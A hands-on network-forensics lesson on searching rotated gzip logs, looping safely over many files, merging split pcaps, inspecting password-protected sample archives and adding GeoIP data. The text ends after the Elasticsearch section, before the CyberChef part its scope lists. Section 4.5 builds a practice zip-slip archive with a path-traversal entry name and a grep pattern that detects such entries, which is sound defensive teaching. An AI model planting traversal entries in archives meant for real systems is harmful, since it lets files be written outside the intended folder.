---
title: "1.14 — Working Environment Tips: Compressed Logs, Many Files, Encrypted Archives, GeoIP, CyberChef"
tags:
  - training
  - network-forensics
  - command-line
  - geoip
  - cyberchef
---

# 1.14 — Working Environment Tips: Compressed Logs, Many Files, Encrypted Archives, GeoIP, CyberChef { #working-environment-tips }

!!! abstract "Scope of this lesson"
    - **Search rotated and `.gz`-compressed logs without unpacking them** (`zgrep`), and read them back to back **in time order** (`zcat -f`, working out the file order)
    - When there are dozens or hundreds of files: `for` loops, `find` and `xargs`, and **the trap of file names with spaces**
    - [Caution] pcaps split by time cut TCP sessions in half: analyse each file on its own and a downloaded file comes out **only as fragments** (tested directly)
    - Password-protected archives: **list before you extract**, the two kinds of ZIP encryption (ZipCrypto and AES), 7z header encryption, and entries whose paths escape the target folder (zip-slip)
    - Setting up a GeoIP database: an account and `geoipupdate`, hooking it into tshark and Elasticsearch, and **how far you can trust** location data
    - Peeling encoding layers one at a time with CyberChef, and what to watch for when the input is sensitive

!!! note "Lab environment and notation"
    **(Actual output)** comes from this environment (Ubuntu 24.04) with GNU gzip 1.12, GNU grep 3.11, GNU findutils 4.9.0, bash 5.2, tshark, mergecap and capinfos 4.2.2, 7-Zip 23.01, Info-ZIP UnZip 6.00 and Zip 3.0, `mmdblookup` 1.9.1 from libmaxminddb, and Elasticsearch 9.4.3 (Docker), run on 2026-12-09. The proxy logs are practice logs **I generated** in a Squid-like native format, and the pcaps are the practice `extra.pcap` from [lesson 2.4](../part-2/lab-http-profiling.md), split into pieces. The GeoIP database is **a practice file containing only documentation address ranges**, which I built myself; the country and city names in it are made up. The whole scenario is **(Hypothetical)**. CyberChef wasn't run in this environment, so I describe **recipes (the method) only** and show the **(Actual output)** of command-line tools that do the same job.

## 1. Where you get stuck before the techniques even start { #why-tips }

**(Hypothetical)** The case material arrives all at once: a bundle of proxy logs (`access.log`, `access.log.1`, `access.log.2.gz` …), a set of pcaps the sensor saved in hourly slices, a ZIP file from the endpoint team protected with the password `infected` (a suspicious sample), and a list of IP addresses from the threat intel team.

You've got all the analysis techniques from lessons 1–13 ready to go. In practice, though, the first half hour goes on **"how do I open this, and how do I run it over everything at once?"** This lesson is a toolkit to cut that half hour down.

A question first. If you get a tool's usage slightly wrong, what's the most dangerous outcome? An error that stops everything?

Stopping is actually fine, because you know straight away that something's wrong. The real danger is a **silent failure**: the tool looks at only part of the data and answers **"0 hits" without any error**. Almost every example in this lesson has that shape. `grep` can't see inside compressed files and returns 0; a loop splits file names the wrong way and still returns 0; tshark without a GeoIP database returns 0 for a filter. So one habit runs through the whole lesson: **with every result, write down what was examined, and how much of it.**

**Figure 1. The first half hour after case material arrives**

```mermaid
flowchart TD
    A["Material arrives"] --> H["Hash it as received"]
    H --> L["Compressed, rotated logs<br/>zgrep · zcat -f · file order"]
    H --> P["Many pcaps<br/>find · xargs · mergecap"]
    H --> Z["Password-protected archive<br/>list → empty folder → hash"]
    H --> I["IP list<br/>GeoIP enrichment · record DB version"]
    H --> E["Encoded strings<br/>CyberChef · command line"]
    L --> R["Result + coverage<br/>file count · line count · tool versions"]
    P --> R
    Z --> R
    I --> R
    E --> R
```

**What to look for:** every branch starts at "hash it as received" and ends at "result + coverage". The tools in the middle differ by material, but the first and last steps never change. Hash the originals before you touch them (lesson 1.11), and whenever you write down a result, note **what it was based on and how much of it**.

## 2. Rotated logs: searching without unpacking { #rotated-logs }

### 2.1 What log rotation is { #log-rotation }

Log files keep growing, so most servers **rotate** them on a schedule (daily, weekly). On Linux this is usually `logrotate`'s job. It renames the current `access.log` to `access.log.1`, starts a fresh `access.log`, and bumps older files up a number (`.2.gz`, `.3.gz`), compressing them as it goes. With `delaycompress` in the config, **the most recent previous file (`.1`) is left uncompressed**, because a program may still have it open.

Think of it as a **diary**. When one volume is full you start a new one, keep the last volume on the desk (`.1`), and tie the older ones up and put them in a box (`.gz`). Where the analogy breaks: diaries pile up in the box forever, but log rotation **deletes the oldest file** once it goes past the `rotate` count in the config. So how many days of logs survive is decided by server configuration, and that config file is evidence in its own right ([lesson 2.4, section 2.1](../part-2/lab-http-profiling.md#evidence-collection)).

**(Hypothetical)** This is the case from [lesson 2.4, section 7.1](../part-2/lab-http-profiling.md#older-evidence), where we asked for proxy logs from an earlier period (you can follow along with this lesson alone). The administrator sent five files that were still on the backup server.

```bash
ls -l
```

**(Actual output)**

```text
total 644
-rw-r--r-- 1 root root 254258 Oct 21 23:59 access.log
-rw-r--r-- 1 root root 265519 Oct 20 23:59 access.log.1
-rw-r--r-- 1 root root  42386 Oct 19 23:59 access.log.2.gz
-rw-r--r-- 1 root root  41044 Oct 18 23:59 access.log.3.gz
-rw-r--r-- 1 root root  42756 Oct 17 23:59 access.log.4.gz
```

`.1` isn't compressed (`delaycompress`), and from `.2.gz` onwards the files are compressed to about a sixth of their size. Each file holds one day. Note right now that we asked for logs from 10-12 but only got them from 10-17. The earlier days may already have been rotated away, and if so the finding isn't "no requests from 10-12 to 10-16" but "**that period couldn't be examined**".

### 2.2 grep can't see inside .gz files { #grep-vs-zgrep }

We're looking for requests containing `pdfmerge`, the name of the suspicious installer. The first command that comes to mind is this:

```bash
grep -c pdfmerge access.log*
```

- `grep -c pattern files`: counts, per file, the **number of lines** containing the pattern.
- `access.log*`: every file whose name starts with `access.log`. The shell expands the names and passes them in.

**(Actual output)**

```text
access.log:0
access.log.1:0
access.log.2.gz:0
access.log.3.gz:0
access.log.4.gz:0
```

Zero in all five files, and the exit code is 1 (no match). So can we report "no `pdfmerge` requests in five days"?

No. `grep` reads the **compressed bytes** of a `.gz` file as they are. In compressed form the text `pdfmerge` simply isn't there, so of course it isn't found, and there's no error or warning. That's the silent failure from section 1. To search inside compressed files, use `zgrep`.

```bash
zgrep -c pdfmerge access.log*
```

- `zgrep`: a script that ships with gzip. If a file is gzip-compressed it decompresses it on the fly and feeds it to `grep`; uncompressed files go straight through. So a mix of `.1` and `.gz` files works in one go.
- The options are the same as `grep`'s (`-c`, `-h`, `-i`, `-E` …).

**(Actual output)**

```text
access.log:0
access.log.1:0
access.log.2.gz:1
access.log.3.gz:0
access.log.4.gz:0
```

There's one line in `.2.gz`, the 10-19 file. Let's look at it.

```bash
zgrep -h pdfmerge access.log*
date -u -d @1792371911.482 '+%F %T UTC'
```

- `-h`: don't prefix lines with the file name. Handy when you're feeding the result to another tool.
- `date -u -d @unix_time`: converts the Unix time in the first field (lesson 1.3) to a UTC date.

**(Actual output)**

```text
1792371911.482    365 10.10.6.14 TCP_MISS/200 184320 GET http://tools.example/dl/pdfmerge_setup_2.1.exe - HIER_DIRECT/203.0.113.38 application/octet-stream
2026-10-19 01:05:11 UTC
```

**Interpretation:** ① Observed fact: at 01:05:11 UTC on 10-19, `10.10.6.14` fetched `pdfmerge_setup_2.1.exe` from `tools.example`; the response was 200 and 184,320 bytes. This was invisible to `grep` and only showed up with `zgrep`. ② Hypothesis: the installer on the endpoint "created on 10-19" was downloaded by this request. ③ Conclusion that needs more evidence: matching sizes alone don't make it the same file. We still need the PC that held that address at that time (DHCP records), and a comparison between the endpoint file's hash and the hash of the file extracted in [lesson 2.4, section 7.2](../part-2/lab-http-profiling.md#extract-and-hash).

!!! tip "Other compression formats"
    `xzgrep`/`xzcat` handle `.xz`, `bzgrep`/`bzcat` handle `.bz2`, and `zstdgrep`/`zstdcat` handle `.zst` (the relevant package has to be installed). If formats are mixed, check with `file access.log*` first; some files are compressed even though their names don't end in `.gz`.

### 2.3 Reading them back to back: zcat -f and time order { #zcat-order }

Next, we want to stream all five days **as one continuous flow** into another tool (awk, or the combined log from lesson 2.4). `zcat` decompresses gzip to standard output.

```bash
zcat access.log* | wc -l
```

**(Actual output)** (error part only)

```text
gzip: access.log: not in gzip format
```

It trips over the uncompressed `access.log` and `access.log.1`. Add `-f` (force) and files that aren't gzip are **passed through unchanged**.

```bash
zcat -f access.log* | wc -l
```

**(Actual output)**

```text
10868
```

Five days, 10,868 lines. But are those lines **in time order**? The shell expands `access.log*` in **alphabetical (lexical) order**: `access.log`, `access.log.1`, `access.log.2.gz` … so the **newest file comes first** and the dates run backwards. Counting the places where time goes backwards shows it straight away.

```bash
zcat -f access.log* | awk '$1 < prev {n++} {prev=$1} END {print n+0}'
```

- `$1 < prev {n++}`: if this line's time (first field) is earlier than the previous line's, i.e. time went backwards, count one.
- `{prev=$1}`: remember this line's time.
- `END {print n+0}`: once everything's read, print the count. The `+0` prints 0 rather than an empty string if nothing was counted.

**(Actual output)**

```text
4
```

Time goes backwards at the four file boundaries. To feed the files **oldest first**, sort by modification time.

```bash
ls -tr access.log*
zcat -f $(ls -tr access.log*) | awk '$1 < prev {n++} {prev=$1} END {print n+0}'
```

- `ls -t`: newest modification time first; `-r` reverses that, so **oldest first**.

**(Actual output)**

```text
access.log.4.gz
access.log.3.gz
access.log.2.gz
access.log.1
access.log
0
```

Now it's 0. But let's add a condition. What happens to `ls -tr` if the **modification times changed** while the evidence was being copied (say `cp` was used without `-p`, or the files came zipped up in an email)?

They'd all end up with roughly the copy time, and the order could be scrambled. So it pays to know two other approaches. First, sort by **the number in the name** with `ls -rv`. `-v` compares numbers inside names as numbers (so `.10` comes after `.9`), and `-r` reverses it so the highest number (the oldest) comes first. For this bundle it gave the same order as `ls -tr`. Second, and most reliable, look at **the first and last timestamps inside each file**.

```bash
for f in $(ls -rv access.log*); do
  printf '%s\t' "$f"
  zcat -f "$f" | awk 'NR==1{a=$1} END{printf "%s ~ %s\n", strftime("%F %T",a,1), strftime("%F %T",$1,1)}'
done
```

- `NR==1{a=$1}`: remember the first line's time in `a`.
- `END{…}`: after the last line, print the first and last times as UTC dates. The third argument `1` to `strftime` means UTC (a GNU awk feature).
- The `$(ls …)` in this loop has the spaces trap we'll see in section 3.1, but rotated log names don't contain spaces, so it's fine here.

**(Actual output)**

```text
access.log.4.gz	2026-10-17 00:00:00 ~ 2026-10-17 23:58:34
access.log.3.gz	2026-10-18 00:00:00 ~ 2026-10-18 23:59:09
access.log.2.gz	2026-10-19 00:00:00 ~ 2026-10-19 23:59:47
access.log.1	2026-10-20 00:00:00 ~ 2026-10-20 23:59:58
access.log	2026-10-21 00:00:00 ~ 2026-10-21 23:59:58
```

This table can go straight into a report, because it shows that **the evidence we examined runs from 10-17 00:00 to 10-21 23:59 with no missing days**. If there were a gap between dates, this table would show it immediately.

!!! warning "[Caution] A compressed file's hash isn't a hash of its content"
    A gzip header can carry details such as when it was compressed, so **recompressing the same log can change its hash.** Record the integrity of what you received with the hashes of the files as received (`sha256sum access.log*`), and when you want to check whether two copies have the same **content**, compare the hashes of the decompressed content, e.g. `zcat -f file | sha256sum`.

## 3. When there are many files: loops, find, xargs { #many-files }

### 3.1 The spaces trap in for loops { #for-loop-spaces }

**(Hypothetical)** The sensor saved pcaps in hourly slices, and someone copied one of them by hand and named it `night shift copy.pcap`. We want to count the HTTP requests in each of the five files. Let's write the loop the way you often see it online.

```bash
for f in $(ls *.pcap); do
  printf '%s: ' "$f"
  tshark -r "$f" -Y http.request 2>/dev/null | wc -l
done
```

- `$(ls *.pcap)`: takes `ls`'s output as **one string** and hands it to the loop.
- `tshark -r "$f" -Y http.request`: reads the file and shows only HTTP request packets; `wc -l` counts the lines.
- `2>/dev/null`: throws away tshark's notices and errors. People often add this to keep the screen tidy, but this time it's the culprit.

**(Actual output)**

```text
cap_00000_20261102020000.pcap: 17
cap_00001_20261102030001.pcap: 18
cap_00002_20261102101215.pcap: 2
cap_00003_20261102104011.pcap: 0
night: 0
shift: 0
copy.pcap: 0
```

Five files, but seven lines. Why?

The shell **splits** the string from `$(…)` **on whitespace** into a list of words (word splitting). So `night shift copy.pcap` became three items, `night`, `shift` and `copy.pcap`. tshark complained that those files don't exist, but `2>/dev/null` threw the complaints away. What's left is **three lines of 0**, and on its own the table reads as "no requests in that period".

It's like **calling the roll by splitting names at the spaces**: one person called "night shift copy" gets called out as three people, "night", "shift" and "copy". Where the analogy breaks: in a classroom someone would say "there's nobody by that name", but a loop written to discard the replies (errors) just writes down 0 and moves on.

The fix is simple. Don't take `ls`'s output; use **the shell's wildcard directly**, and **always quote** the variable.

```bash
for f in *.pcap; do
  printf '%s: ' "$f"
  tshark -r "$f" -Y http.request 2>/dev/null | wc -l
done
```

- `for f in *.pcap`: the shell hands over each file name **whole**, one at a time. Spaces don't split it.
- `"$f"`: without quotes it would be split again here. Quote variables out of habit.

**(Actual output)**

```text
cap_00000_20261102020000.pcap: 17
cap_00001_20261102030001.pcap: 18
cap_00002_20261102101215.pcap: 2
cap_00003_20261102104011.pcap: 0
night shift copy.pcap: 0
```

Five lines, and they add up to 37, the same as the number of requests in the original file (lesson 2.4). **Checking totals against the original** like this is the cheapest way to catch a silent failure. And add `2>/dev/null` only after you've checked the results; on the first run it's better to see the errors.

### 3.2 Many files at once with find and xargs { #find-xargs }

If the files are scattered across subfolders, or there are hundreds of them, it's easier to find them with `find` and hand them to `xargs`. Spaces need care here too.

```bash
find . -name '*.pcap' -print0 \
  | xargs -0 -n1 -P4 sh -c 'printf "%s\t%s\n" "$1" "$(tshark -r "$1" -Y http.request 2>/dev/null | wc -l)"' _
```

Line by line:

- `find . -name '*.pcap'`: finds files ending in `.pcap` in the current folder and below. The quotes around `'*.pcap'` stop the shell expanding it first, so `find` gets it as is.
- `-print0`: separates the names with a **null character (byte 0)** instead of a newline. File names can contain spaces and even newlines, but never a null.
- `xargs -0`: reads its input split on null characters. It's the partner of `-print0`.
- `-n1`: passes one file per command.
- `-P4`: runs four at a time. With hundreds of large pcaps this saves a lot of time.
- `sh -c '…' _`: runs a small shell script that receives the file name as `$1`. The trailing `_` is a placeholder that fills the `$0` slot.

**(Actual output)**

```text
./cap_00002_20261102101215.pcap	2
./cap_00001_20261102030001.pcap	18
./night shift copy.pcap	0
./cap_00000_20261102020000.pcap	17
./cap_00003_20261102104011.pcap	0
```

The name with spaces was handled properly, but **the order is jumbled**. With `-P4` running jobs in parallel, whichever finishes first prints first. So when you run in parallel, **always print the file name** on every result line, and `sort` at the end if you need to.

### 3.3 [Caution] Split pcaps cut sessions in half { #split-sessions }

In section 3.1's table, `cap_00003` and `night shift copy.pcap` had 0 requests. But neither file is empty; they hold 60 and 22 packets. So what's in them?

```bash
capinfos -c -a -e cap_00002_20261102101215.pcap cap_00003_20261102104011.pcap "night shift copy.pcap"
```

- `capinfos`: a Wireshark tool that summarises a pcap. `-c` packet count, `-a` first packet time, `-e` last packet time.

**(Actual output)** (relevant lines)

```text
File name:           cap_00002_20261102101215.pcap
Number of packets:   60
First packet time:   2026-11-02 10:12:15.911735
Last packet time:    2026-11-02 10:40:11.764803
File name:           cap_00003_20261102104011.pcap
Number of packets:   60
First packet time:   2026-11-02 10:40:11.765203
Last packet time:    2026-11-02 10:40:11.788807
File name:           night shift copy.pcap
Number of packets:   22
First packet time:   2026-11-02 10:40:11.789207
Last packet time:    2026-11-02 10:40:16.809208
```

The **last packet** of `cap_00002` is at 10:40:11.764, exactly when the installer download was requested (lesson 2.4). The response, the 184,320-byte file body, is spread across the next two files. What happens if we export objects from each file separately?

```bash
for f in *.pcap; do
  d="exp_$(basename "$f" .pcap | tr ' ' _)"
  mkdir -p "$d"
  tshark -r "$f" --export-objects "http,$d" >/dev/null 2>&1
done
```

- `basename "$f" .pcap`: strips `.pcap` from the name; `tr ' ' _` turns spaces into underscores to make a folder name.
- `--export-objects "http,folder"`: writes out the bodies exchanged over HTTP as files (lesson 1.13).

**(Actual output)** (summary)

| File | What came out |
| --- | --- |
| `cap_00002…` | `pdfmerge` (53 bytes, the HTML page before the download) |
| `cap_00003…` | 26 unnamed fragments (`object6`, `object10` …), 37,648 bytes in total |
| `night shift copy.pcap` | 6 unnamed fragments, 7,913 bytes in total |

The installer **didn't come out anywhere**. Instead we got fragments with meaningless `objectN` names, and even added together they fall well short of 184,320 bytes. The request is in one file and the start and end of the response are in two others, so **no single file contains a complete HTTP response** (count `-Y http.response` in `cap_00003` and you get 0).

It's like **posting a long letter one page per envelope**: open any single envelope and you only see sentences cut off at both ends. Where the analogy breaks: a person can put the pages back in order by their page numbers, but the tool, even using TCP sequence numbers, needs every piece **in the same input**.

So session-level analysis (extracting bodies, following streams) is done **after merging**.

```bash
mergecap -w merged.pcap *.pcap
tshark -r merged.pcap -Y http.request 2>/dev/null | wc -l
mkdir -p exp_merged && tshark -r merged.pcap --export-objects http,exp_merged >/dev/null 2>&1
sha256sum exp_merged/pdfmerge_setup_2.1.exe
```

- `mergecap -w output inputs`: merges several pcaps into one. By default it **interleaves packets by timestamp** (`-a` just concatenates them, ignoring time). The unquoted `*.pcap` is fine here, because the shell passes each name whole.

**(Actual output)**

```text
37
bb8b38e01ca749210db6a5f61cefe55859ba4b63a6d44766e1d7523e78d6e273  exp_merged/pdfmerge_setup_2.1.exe
```

37 requests, and the installer comes out with **the same hash** as in lesson 2.4, section 7.2.

**Interpretation:** ① Observed fact: the installer didn't come out of any of the split files individually, but it did come out of the merged file. ② The tempting wrong hypothesis: "the sensor failed to capture that file". In fact it was captured; **the unit of analysis was smaller than the session**. ③ Working rule: packet-level counts (such as counting requests) can be done per file, but session-level work is done after merging the files for the time window of interest with `mergecap`. Include the files either side of the boundary to be safe. If a full day is too big, first filter each file down to the host of interest with BPF (`tcpdump -r input -w output 'host 10.10.6.14'`, lesson 1.7) and merge the small files.

## 4. Password-protected archives { #encrypted-archives }

### 4.1 Why send things with a password? { #why-password }

When people swap suspicious samples, the convention is to zip them with a **well-known password** such as `infected`. The point isn't secrecy. It stops mail servers and antivirus from deleting the file, and stops the recipient **double-clicking and running it by accident**. So the password is less a lock and more a **"handle with care" sticker**.

The order for handling a received archive never changes: **① hash it as received → ② list it before extracting → ③ extract into a new empty folder → ④ hash what came out.** And suspicious files are only handled in an isolated analysis environment (lesson 1.5, section 7.4).

### 4.2 List first: 7z l -slt { #list-first }

```bash
7z l -slt sample_zipcrypto.zip
```

- `7z l`: lists the archive's contents. Nothing is extracted.
- `-slt`: shows **detailed technical information** for each entry.

**(Actual output)** (entry section only)

```text
Path = sample.bin
Size = 184320
Packed Size = 184362
Modified = 2026-12-09 13:57:01
Encrypted = +
CRC = C9E91A3D
Method = ZipCrypto Deflate
Host OS = Unix
```

We didn't give a password, yet quite a lot is visible: the file name, original size, modification time, and even the **CRC** (a 32-bit check value calculated over the decompressed content). That's because ZIP encrypts only the file contents and leaves **the listing (the central directory) in plaintext**. If the ZIP was carved from network traffic as in lesson 1.13, you can say **which file names, of what sizes, were inside** without knowing the password.

Always look at `Method`. `ZipCrypto` is ZIP's **old encryption scheme**, and there's another scheme that shares the ZIP name.

### 4.3 ZipCrypto and AES: why unzip can't open it { #zipcrypto-vs-aes }

Here's the listing for the same file in an AES-encrypted ZIP.

```bash
7z l -slt sample_aes.zip | grep -E '^(Path|Encrypted|Method|CRC|Size) ='
```

**(Actual output)**

```text
Path = sample_aes.zip
Path = sample.bin
Size = 184320
Encrypted = +
CRC = 
Method = AES-256 Store
```

The first `Path` is the archive itself; entries start from the second. This time `CRC` is **empty**. One form of the AES scheme doesn't record the CRC at all, since it could give clues about the content. Now try the `unzip` that comes with most Linux systems:

```bash
unzip -P infected -d t1 sample_aes.zip
```

- `-P password`: gives the password on the command line. It ends up in your shell history, so don't use it for real secrets; use it only for conventional ones like `infected`.
- `-d t1`: extracts into the `t1` folder.

**(Actual output)**

```text
Archive:  sample_aes.zip
   skipping: sample.bin              need PK compat. v5.1 (can do v4.6)
```

The exit code is 81 (skipped because of unsupported encryption or compression). "Needs PK compat. v5.1, I can only do v4.6" means this `unzip` (6.00) **doesn't know the AES scheme**. The password isn't wrong. 7-Zip will open it.

```bash
7z x -pinfected -ot2 sample_aes.zip
sha256sum t2/sample.bin
```

- `7z x`: extracts with folder structure preserved. `-ppassword` and `-ofolder` are written **with no space**.

**(Actual output)** (trimmed)

```text
Everything is Ok
bb8b38e01ca749210db6a5f61cefe55859ba4b63a6d44766e1d7523e78d6e273  t2/sample.bin
```

!!! warning "[Caution] ZipCrypto is only a 'handle with care' sticker"
    A **known-plaintext attack** on ZipCrypto has been in the public research for a long time: if you know part of a file's content, you can decrypt the archive without the password. It's fine for the sample-sharing convention, but when you send genuinely sensitive evidence in a ZIP, use **the AES scheme** or a different encryption tool, and pass the password over a separate channel.

### 4.4 7z header encryption { #header-encryption }

The 7z format can **encrypt the listing too** (`-mhe=on`, header encryption).

```bash
7z l sample_hidden.7z
7z l -pwrong sample_hidden.7z
7z l -pinfected sample_hidden.7z
```

**(Actual output)** (summary)

```text
# no password: asks "Enter password (will not be echoed):" before showing any listing
# wrong password:
ERRORS:
Headers Error
# right password:
2026-12-09 13:57:01 ....A       184320       184336  sample.bin
```

Without the password you can't see **even the file names**, and a wrong password just gives "Headers Error". When the same file was archived without header encryption (`-mhe=off`), `sample.bin` showed in the listing with no password.

Why does this matter in an investigation? **(Hypothetical)** Suppose, as in lesson 1.13, you carve an archive out of a plaintext upload and it turns out to be a 7z with its headers encrypted. All you can say is its size, its time, and the fact that "header encryption was used". ① Observed fact: a 7z of that size was uploaded at that time, with its listing encrypted. ② Hypothesis: there was an intent to hide the contents (ordinary users rarely turn this option on deliberately). ③ Conclusion that needs more evidence: to say **what** left, you need traces of the archive being created on the endpoint (command history, the source files, 7-Zip execution records) or the password. The network alone takes you as far as "an encrypted bundle of something left".

### 4.5 zip-slip: entries trying to escape the folder { #zip-slip }

Whoever builds an archive can name its entries however they like. If a name starts with `../../`, or is an absolute path starting with `/`, a naive extraction program may write the file **outside the folder you chose**. When this was reported across many libraries at once in 2018, it got the name **zip-slip**.

For practice I built a ZIP with an entry called `../../tmp_a4_planted.txt`. First, filter the listing for suspicious names.

```bash
7z l -slt slip.zip | grep '^Path = ' | grep -E '^Path = (/|.*\.\./)'
```

- First `grep`: keeps only lines starting with `Path = ` (the entry names).
- Second `grep -E`: keeps only names that start with `/` (absolute paths) or contain `../`.

**(Actual output)**

```text
Path = ../../tmp_a4_planted.txt
```

One hit. Extracting the archive inside an `s1/a/b` folder gives:

**(Actual output)** `unzip` 6.00

```text
 extracting: report.txt
warning:  skipped "../" path component(s) in ../../tmp_a4_planted.txt
 extracting: tmp_a4_planted.txt
```

`unzip` warned, stripped the `../`, and extracted **inside the folder**. 7-Zip 23.01 also stripped the `../` and extracted inside the folder, but it did so **without any warning**, printing only "Everything is Ok". Today's mainstream tools protect you like this, but that's no reason to skip the listing, for two reasons. First, there's no guarantee that analysis scripts or older tools offer the same protection. Second, you may not be able to tell from the output folder alone that a tool **quietly renamed** something while extracting. If you want to write "the entry name inside the archive was `../../tmp_a4_planted.txt`" in a report, you have to look at the listing first. Hence the rule: **list → new empty folder → extract as an ordinary user**. Never extract inside the evidence folder or with admin rights.

## 5. GeoIP: putting a location on an IP address { #geoip }

### 5.1 What a GeoIP database is { #geoip-what }

A **GeoIP database** is a table that attaches an **estimated location** (country, region, city, latitude and longitude, accuracy radius) to each IP address range. In the same way, an ASN database attaches an **Autonomous System Number (ASN)** and the organisation's name to each range. The common ones are MaxMind's free edition (GeoLite) and paid edition (GeoIP), in the `.mmdb` (MaxMind DB) file format. Wireshark, Zeek, Elasticsearch and Arkime all read it.

Think of it as **the area code of a phone number**: if a landline number starts with 02 in Seoul (or 02 in Sydney), you guess the city. Where the analogy breaks is exactly why this tool needs care. Just as mobile and internet phone numbers can be somewhere other than their area code suggests, behind **a VPN, a cloud provider, a CDN or a mobile carrier's large-scale NAT** an IP points not at the real user but at **where that equipment sits** (or where it's registered). And while area code tables hardly ever change, the owners and locations of IP addresses **change all the time**.

### 5.2 Setting up: account, licence key, geoipupdate { #geoip-setup }

Even MaxMind's free edition needs **an account and a licence key** to download. Downloading and updating is done by the official `geoipupdate` tool, configured in a file (`GeoIP.conf`) that looks like this:

```text
AccountID 000000
LicenseKey your_licence_key_here
EditionIDs GeoLite2-ASN GeoLite2-City GeoLite2-Country
DatabaseDirectory /var/lib/GeoIP
```

- `AccountID`, `LicenseKey`: your account number and key. If you'd rather not keep the key in the config file, the `GEOIPUPDATE_LICENSE_KEY_FILE` environment variable can point to **a file containing the key** instead.
- `EditionIDs`: the databases to fetch, separated by spaces.
- `DatabaseDirectory`: where to store them. You can override it with `-d` at run time.

```bash
geoipupdate -v -f /etc/GeoIP.conf
```

- `-v`: prints what it's doing in detail. `-f`: location of the config file.

MaxMind's documentation example runs this from cron **twice a week**. For forensics, though, there's a more important habit: since the database keeps changing, **record the database version (build time) alongside every result**. Look up the same IP three months later and you may get a different country. You can see the version with `mmdblookup --verbose` (section 5.3). Keeping old editions would be nice, but the free licence requires you to **delete old copies within 30 days of a new release** (checked 2026-12-09; licence terms can change), so recording the version is the practical approach.

### 5.3 Trying it with a practice database { #practice-mmdb }

The example addresses in this series (documentation ranges such as `203.0.113.0/24`) have no location in any real database. So I built **a practice `.mmdb` containing only documentation ranges**, using the Python `mmdb-writer` package. The country names are made up, and the country codes are `XA`, `XB` and `XC`, which the international standard (ISO 3166-1) **reserves for user assignment**.

```python
from mmdb_writer import MMDBWriter
from netaddr import IPSet

w = MMDBWriter(ip_version=6, ipv4_compatible=True,
               database_type='GeoLite2-City', languages=['en'],
               description={'en': 'practice DB for documentation ranges (not real geolocation)'})
w.insert_network(IPSet(['203.0.113.0/25']),
    {'country': {'iso_code': 'XA', 'names': {'en': 'Exampleland'}},
     'city': {'names': {'en': 'Port Sample'}},
     'location': {'latitude': -33.0, 'longitude': 151.0, 'accuracy_radius': 100}})
w.insert_network(IPSet(['203.0.113.128/25']),
    {'country': {'iso_code': 'XB', 'names': {'en': 'Testonia'}}})
w.insert_network(IPSet(['198.51.100.0/24']),
    {'country': {'iso_code': 'XC', 'names': {'en': 'Docuvia'}}})
w.to_db_file('Practice-City.mmdb')
```

- `database_type='GeoLite2-City'`: the "type" label inside the file. Wireshark and Elasticsearch use it to treat the file as a city database. It doesn't mean the data is really MaxMind's.
- `insert_network(range, value)`: attaches location data to an address range. The structure of the value (`country.iso_code`, `city.names.en`, `location.accuracy_radius`) matches the shape of a real city database.

Look-ups are done with `mmdblookup`.

```bash
mmdblookup --file Practice-City.mmdb --ip 203.0.113.80 country names en
mmdblookup --file Practice-City.mmdb --ip 203.0.113.80 location
mmdblookup --file Practice-City.mmdb --ip 10.10.6.14 country names en
mmdblookup --file Practice-City.mmdb --ip 203.0.113.80 --verbose
```

- `--file`, `--ip`: the database and the address to look up. The trailing `country names en` is the **path** to follow inside the value.
- `--verbose`: also prints the database metadata (version information).

**(Actual output)** (trimmed)

```text
  "Exampleland" <utf8_string>
  {
    "latitude": -33.000000 <double>
    "longitude": 151.000000 <double>
    "accuracy_radius": 100 <uint16>
  }
  Could not find an entry for this IP address (10.10.6.14)
  Database metadata
    Build epoch:   1796824638 (2026-12-09 13:57:18 UTC)
    Type:          GeoLite2-City
```

The private address `10.10.6.14` has **no entry**. Private addresses exist everywhere, so they can't have a location. An `accuracy_radius` of 100 means "**somewhere within 100 km** of this point". Coordinates printed to several decimal places don't mean they're that precise. `Build epoch` is the version information from section 5.2.

### 5.4 Hooking it into tshark and Wireshark { #geoip-wireshark }

In Wireshark, register **the folder** containing your `.mmdb` files under *Name Resolution → MaxMind database directories* in the preferences, and location fields are added for each IP. In tshark you can override the same setting for a single run.

```bash
tshark -o 'uat:maxmind_db_paths:"/tmp/a4/geo"' -r extra.pcap \
  -Y 'ip.geoip.dst_country' -T fields -e ip.dst -e ip.geoip.dst_country -e ip.geoip.dst_city \
  | sort | uniq -c
```

- `-o 'uat:maxmind_db_paths:"folder"'`: for this run only, sets `maxmind_db_paths`, a setting Wireshark keeps as a table (UAT, User Accessible Table), to this folder. You give it **a folder**, not a file.
- `-Y 'ip.geoip.dst_country'`: keeps only packets that have a destination country attached.
- `-e ip.geoip.dst_country -e ip.geoip.dst_city`: the destination's country and city name fields.
- `sort | uniq -c`: groups identical lines and counts them.

**(Actual output)**

```text
      8 198.51.100.140	Docuvia	
     82 203.0.113.80	Exampleland	Port Sample
```

There are also fields that ignore direction. Counting in the same file:

| Display filter | Packets |
| --- | --- |
| `ip.geoip.src_country == "Exampleland"` | 41 |
| `ip.geoip.dst_country == "Exampleland"` | 82 |
| `ip.geoip.country == "Exampleland"` | 123 |

`ip.geoip.country` matches if **either** source or destination matches (41 + 82 = 123). And counting `-Y 'ip.geoip.dst_country'` without `-o`, i.e. with no database, gave **0**. The filter syntax is valid, so there's no error either: another silent failure. If a GeoIP field gives you 0, first check that the database is actually hooked up.

### 5.5 Hooking it into Elasticsearch { #geoip-elasticsearch }

Elasticsearch ingest pipelines (lesson 2.13) have a `geoip` processor. By default it **downloads** MaxMind's free city, country and ASN databases **by itself**. So what happens in an analysis environment with no internet access (which is usually the case where evidence is handled)?

```bash
curl -s -XPUT localhost:9200/_ingest/pipeline/geo-default -H 'Content-Type: application/json' -d '
{"processors":[{"geoip":{"field":"destination.ip","target_field":"destination.geo"}}]}'

curl -s -XPOST 'localhost:9200/_ingest/pipeline/geo-default/_simulate?filter_path=docs.doc._source' \
  -H 'Content-Type: application/json' -d '
{"docs":[{"_source":{"destination":{"ip":"203.0.113.80"}}}]}'
```

- First command: creates a pipeline that looks up the `destination.ip` field and puts the result in `destination.geo`.
- Second command, `_simulate`: runs a document through the pipeline **as a trial**, without actually storing it. `filter_path` keeps only the result's `_source`.

**(Actual output)**

```text
{"docs":[{"doc":{"_source":{"destination":{"ip":"203.0.113.80"},"tags":["_geoip_database_unavailable_GeoLite2-City.mmdb"]}}}]}
```

Instead of location fields, a **tag** was added, meaning the database couldn't be downloaded (`_ingest/geoip/stats` also showed one failed download). The document is stored without any error, so unless you look for this tag it's easy to mistake these for "addresses with no location data".

